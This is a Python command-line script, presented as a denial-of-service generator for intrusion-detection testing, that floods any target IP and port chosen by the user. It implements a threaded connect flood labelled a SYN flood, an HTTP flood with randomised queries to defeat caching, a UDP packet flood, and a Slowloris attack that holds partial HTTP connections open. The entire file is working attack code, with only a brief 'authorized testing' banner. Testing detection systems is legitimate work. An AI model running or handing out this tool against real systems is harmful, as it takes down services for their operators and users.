#!/usr/bin/env python3
"""
DoS Attack Generator
Generates Denial of Service attacks for IDS testing
"""

import socket
import sys
import time
import argparse
import random
import threading
from concurrent.futures import ThreadPoolExecutor
import requests

class DoSAttacker:
    def __init__(self, target, port=80, verbose=True):
        self.target = target
        self.port = port
        self.verbose = verbose
        self.packets_sent = 0
        self.requests_sent = 0
        self.lock = threading.Lock()
    
    def log(self, message):
        if self.verbose:
            print(message)
    
    def syn_flood(self, duration=30, threads=10):
        """
        SYN Flood attack (requires raw sockets - may need root)
        Creates half-open connections
        """
        self.log(f"\n[*] SYN Flood Attack")
        self.log(f"[*] Target: {self.target}:{self.port}")
        self.log(f"[*] Duration: {duration}s")
        self.log(f"[*] Threads: {threads}")
        self.log("=" * 60)
        
        start_time = time.time()
        
        def send_syn():
            while time.time() - start_time < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.1)
                    sock.connect_ex((self.target, self.port))
                    # Don't complete handshake - leave connection half-open
                    with self.lock:
                        self.packets_sent += 1
                    sock.close()
                except:
                    pass
        
        # Launch threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            for _ in range(threads):
                executor.submit(send_syn)
        
        self.log(f"\n[✓] SYN Flood completed: {self.packets_sent} packets sent")
    
    def http_flood(self, duration=30, threads=20, requests_per_thread=100):
        """
        HTTP Flood attack
        Overwhelms web server with HTTP requests
        """
        self.log(f"\n[*] HTTP Flood Attack")
        self.log(f"[*] Target: http://{self.target}:{self.port}")
        self.log(f"[*] Duration: {duration}s")
        self.log(f"[*] Threads: {threads}")
        self.log("=" * 60)
        
        url = f"http://{self.target}:{self.port}/"
        start_time = time.time()
        
        def send_requests():
            count = 0
            while time.time() - start_time < duration and count < requests_per_thread:
                try:
                    # Random query to avoid caching
                    rand_query = f"?r={random.randint(1, 999999)}"
                    requests.get(url + rand_query, timeout=1)
                    with self.lock:
                        self.requests_sent += 1
                    count += 1
                except:
                    pass
                time.sleep(0.01)  # Small delay to avoid local throttling
        
        # Launch threads
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=send_requests)
            t.start()
            threads_list.append(t)
        
        # Wait for completion
        for t in threads_list:
            t.join()
        
        elapsed = time.time() - start_time
        rate = self.requests_sent / elapsed if elapsed > 0 else 0
        
        self.log(f"\n[✓] HTTP Flood completed")
        self.log(f"    Requests sent: {self.requests_sent}")
        self.log(f"    Time: {elapsed:.1f}s")
        self.log(f"    Rate: {rate:.1f} req/s")
    
    def udp_flood(self, duration=30, threads=10, packet_size=1024):
        """
        UDP Flood attack
        Sends large volume of UDP packets
        """
        self.log(f"\n[*] UDP Flood Attack")
        self.log(f"[*] Target: {self.target}:{self.port}")
        self.log(f"[*] Duration: {duration}s")
        self.log(f"[*] Threads: {threads}")
        self.log(f"[*] Packet size: {packet_size} bytes")
        self.log("=" * 60)
        
        start_time = time.time()
        data = random.randbytes(packet_size)
        
        def send_udp():
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            while time.time() - start_time < duration:
                try:
                    sock.sendto(data, (self.target, self.port))
                    with self.lock:
                        self.packets_sent += 1
                except:
                    pass
            sock.close()
        
        # Launch threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            for _ in range(threads):
                executor.submit(send_udp)
        
        elapsed = time.time() - start_time
        rate = self.packets_sent / elapsed if elapsed > 0 else 0
        
        self.log(f"\n[✓] UDP Flood completed")
        self.log(f"    Packets sent: {self.packets_sent}")
        self.log(f"    Time: {elapsed:.1f}s")
        self.log(f"    Rate: {rate:.1f} pkt/s")
    
    def slowloris(self, duration=60, connections=100):
        """
        Slowloris attack
        Keeps many connections open by sending partial HTTP requests
        """
        self.log(f"\n[*] Slowloris Attack")
        self.log(f"[*] Target: {self.target}:{self.port}")
        self.log(f"[*] Duration: {duration}s")
        self.log(f"[*] Connections: {connections}")
        self.log("=" * 60)
        
        sockets = []
        start_time = time.time()
        
        # Create initial connections
        for i in range(connections):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(4)
                sock.connect((self.target, self.port))
                sock.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode())
                sock.send(f"Host: {self.target}\r\n".encode())
                sockets.append(sock)
                self.log(f"[{i+1}/{connections}] Connection opened")
            except:
                pass
        
        self.log(f"\n[*] {len(sockets)} connections established")
        self.log("[*] Keeping connections alive...")
        
        # Keep connections alive by sending headers slowly
        while time.time() - start_time < duration:
            for sock in list(sockets):
                try:
                    sock.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
                except:
                    sockets.remove(sock)
            
            time.sleep(10)  # Send header every 10 seconds
            
            # Recreate closed connections
            while len(sockets) < connections and time.time() - start_time < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(4)
                    sock.connect((self.target, self.port))
                    sock.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode())
                    sockets.append(sock)
                except:
                    break
        
        # Close all connections
        for sock in sockets:
            try:
                sock.close()
            except:
                pass
        
        self.log(f"\n[✓] Slowloris attack completed")
        self.log(f"    Peak connections: {len(sockets)}")

def main():
    parser = argparse.ArgumentParser(description='DoS Attack Generator for IDS Testing')
    parser.add_argument('target', help='Target IP address')
    parser.add_argument('-p', '--port', type=int, default=80, help='Target port (default: 80)')
    parser.add_argument('-t', '--type', choices=['syn', 'http', 'udp', 'slowloris'],
                        default='http', help='Attack type (default: http)')
    parser.add_argument('-d', '--duration', type=int, default=30, help='Attack duration in seconds (default: 30)')
    parser.add_argument('--threads', type=int, default=20, help='Number of threads (default: 20)')
    parser.add_argument('-q', '--quiet', action='store_true', help='Quiet mode')
    
    args = parser.parse_args()
    
    print("╔" + "=" * 58 + "╗")
    print("║" + " " * 18 + "DoS ATTACK TOOL" + " " * 25 + "║")
    print("╚" + "=" * 58 + "╝")
    print(f"\n[!] WARNING: Use only for authorized testing")
    print(f"[*] Target: {args.target}:{args.port}")
    print(f"[*] Type: {args.type.upper()}")
    print(f"[*] Duration: {args.duration}s")
    
    attacker = DoSAttacker(args.target, port=args.port, verbose=not args.quiet)
    
    try:
        if args.type == 'syn':
            attacker.syn_flood(duration=args.duration, threads=args.threads)
        elif args.type == 'http':
            attacker.http_flood(duration=args.duration, threads=args.threads)
        elif args.type == 'udp':
            attacker.udp_flood(duration=args.duration, threads=args.threads)
        elif args.type == 'slowloris':
            attacker.slowloris(duration=args.duration, connections=args.threads)
    except KeyboardInterrupt:
        print("\n\n[!] Attack interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(f"\n[!] Error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
